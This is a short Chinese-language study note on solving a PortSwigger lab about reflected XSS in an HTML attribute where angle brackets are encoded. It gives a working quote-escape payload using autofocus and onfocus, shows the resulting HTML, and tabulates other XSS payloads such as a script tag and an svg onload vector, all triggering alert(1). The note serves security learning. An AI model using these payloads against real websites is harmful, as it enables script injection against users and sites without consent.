# 2026-12-19 XSS 属性上下文

## 一、实验

PortSwigger Lab：**Reflected XSS into attribute with angle brackets HTML-encoded**

- 搜索词反射进 HTML 属性里（如 `value="..."`）
- `<` `>` 被 HTML 编码，不能直接插入新标签
- **双引号 `"` 没有编码**，可以逃出属性

## 二、payload

```
" autofocus onfocus=alert(1) x="
```

## 三、拆解

注入后 HTML 变成：

```html
<input value="" autofocus onfocus=alert(1) x="">
```

- 开头 `"` 闭合 `value` 属性的引号
- 插入新属性 `autofocus onfocus=alert(1)`
- 最后的 `x="` 配对剩余引号，保持 HTML 结构完整

触发链：

```
autofocus（自动聚焦）→ onfocus 事件 → alert(1)
```

## 四、关键点

| 编码情况 | 逃出方式 | payload |
|---|---|---|
| 无编码（HTML 正文） | 直接插标签 | `<script>alert(1)</script>` |
| 尖括号被编码，属性内 | 用 `"` 逃出属性 | `" onfocus=alert(1) autofocus x="` |
| 尖括号被编码（DOM） | 属性闭合 | `"><svg onload=alert(1)>` |

## 五、结果

搜索框输入 payload → 弹窗成功。
